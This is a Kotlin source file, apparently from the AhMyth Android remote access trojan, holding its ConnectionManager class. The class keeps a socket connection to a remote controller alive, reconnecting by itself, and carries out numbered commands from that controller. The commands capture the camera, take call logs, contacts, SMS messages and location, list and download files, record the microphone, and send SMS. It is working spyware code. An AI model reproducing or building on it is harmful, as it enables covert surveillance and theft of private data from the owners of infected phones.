package ahmyth.mine.king.ahmyth

import android.content.Context
import android.util.Log
import io.socket.client.Socket
import io.socket.emitter.Emitter
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.launch
import org.json.JSONObject

class ConnectionManager {

    companion object {
        @Volatile private var context: Context? = null
        private var fileManager: FileManager = FileManager()
        private var ioSocket: Socket? = null
        private var connectionJob: Job? = null

        fun startAsync(appContext: Context) {
            context = appContext
            connectionJob?.cancel()
            connectionJob = CoroutineScope(Dispatchers.IO).launch {
                connectWithRetry()
            }
            LogUtils.i("ConnectionManager", "startAsync", "Connection manager started")
        }

        private suspend fun connectWithRetry() {
            var retryCount = 0
            val maxRetries = 10
            val baseDelay = 5000L

            while (retryCount < maxRetries) {
                try {
                    val socket = IOSocket.getInstance(context!!).getIoSocket()
                    ioSocket = socket

                    setupSocketListeners(socket)

                    socket.connect()

                    // Wait for connection or timeout
                    var connected = false
                    val connectTimeout = 30000L
                    val startTime = System.currentTimeMillis()

                    while (!connected && System.currentTimeMillis() - startTime < connectTimeout) {
                        if (socket.connected()) {
                            connected = true
                            LogUtils.i("ConnectionManager", "connectWithRetry", "Socket connected successfully")
                            startHeartbeat(socket)
                            return
                        }
                        kotlinx.coroutines.delay(1000)
                    }

                    if (!connected) {
                        throw Exception("Connection timeout")
                    }

                } catch (e: Exception) {
                    retryCount++
                    val delay = baseDelay * (2L shl (retryCount - 1).coerceAtMost(5)) // Exponential backoff, max 32x
                    LogUtils.e("ConnectionManager", "connectWithRetry", "Connection attempt $retryCount failed: ${e.message}", e)
                    if (retryCount < maxRetries) {
                        LogUtils.d("ConnectionManager", "connectWithRetry", "Retrying in ${delay}ms...")
                        kotlinx.coroutines.delay(delay)
                    }
                }
            }
            LogUtils.e("ConnectionManager", "connectWithRetry", "Max retries reached. Giving up.")
        }

        private fun setupSocketListeners(socket: Socket) {
            socket.on("ping", Emitter.Listener { args ->
                try {
                    socket.emit("pong")
                } catch (e: Exception) {
                    LogUtils.e("ConnectionManager", "setupSocketListeners", "Error sending pong", e)
                }
            })

            socket.on("order", Emitter.Listener { args ->
                if (args.size > 0 && args[0] is Int) {
                    val order = args[0] as Int
                    handleOrder(order, args)
                }
            })

            socket.on(Socket.EVENT_CONNECT_ERROR, Emitter.Listener { args ->
                LogUtils.e("ConnectionManager", "setupSocketListeners", "Connection error: ${if (args.size > 0) args[0] else "unknown"}")
            })

            socket.on(Socket.EVENT_DISCONNECT, Emitter.Listener { args ->
                LogUtils.w("ConnectionManager", "setupSocketListeners", "Disconnected: ${if (args.size > 0) args[0] else "unknown"}")
                // Trigger reconnection
                connectionJob?.cancel()
                connectionJob = CoroutineScope(Dispatchers.IO).launch {
                    connectWithRetry()
                }
            })

            socket.on(Socket.EVENT_CONNECT_TIMEOUT, Emitter.Listener { args ->
                LogUtils.e("ConnectionManager", "setupSocketListeners", "Connection timeout")
            })

            socket.on(Socket.EVENT_ERROR, Emitter.Listener { args ->
                LogUtils.e("ConnectionManager", "setupSocketListeners", "Socket error: ${if (args.size > 0) args[0] else "unknown"}")
            })
        }

        private fun handleOrder(order: Int, args: Array<Any>) {
            CoroutineScope(Dispatchers.IO).launch {
                try {
                    LogUtils.d("ConnectionManager", "handleOrder", "Received order: $order")
                    when (order) {
                        -1 -> CommandHandler.sendCameraList()
                        1 -> if (args.size > 1) CommandHandler.startCamera(args[1] as Int)
                        2 -> if (args.size > 1) CommandHandler.startCamera(0)
                        100 -> CommandHandler.sendCallsLogs()
                        101 -> CommandHandler.sendContacts()
                        102 -> if (args.size > 2) CommandHandler.sendSms(args[1] as String, args[2] as String)
                        103 -> CommandHandler.sendSmsList()
                        104 -> if (args.size > 1) FileManager.downloadFile(args[1] as String)
                        105 -> if (args.size > 1) CommandHandler.sendFileList(args[1] as String)
                        106 -> if (args.size > 1) MicManager.startRecording(args[1] as Int)
                        107 -> CommandHandler.sendLocation()
                        else -> LogUtils.w("ConnectionManager", "handleOrder", "Unknown command: $order")
                    }
                } catch (e: Exception) {
                    LogUtils.e("ConnectionManager", "handleOrder", "Error handling order $order", e)
                }
            }
        }

        private fun startHeartbeat(socket: Socket) {
            CoroutineScope(Dispatchers.IO).launch {
                while (socket.connected()) {
                    try {
                        socket.emit("ping")
                        kotlinx.coroutines.delay(25000) // 25 second heartbeat
                    } catch (e: Exception) {
                        LogUtils.e("ConnectionManager", "startHeartbeat", "Heartbeat failed", e)
                        break
                    }
                }
            }
        }

        fun getSocket(): Socket? = ioSocket
    }
}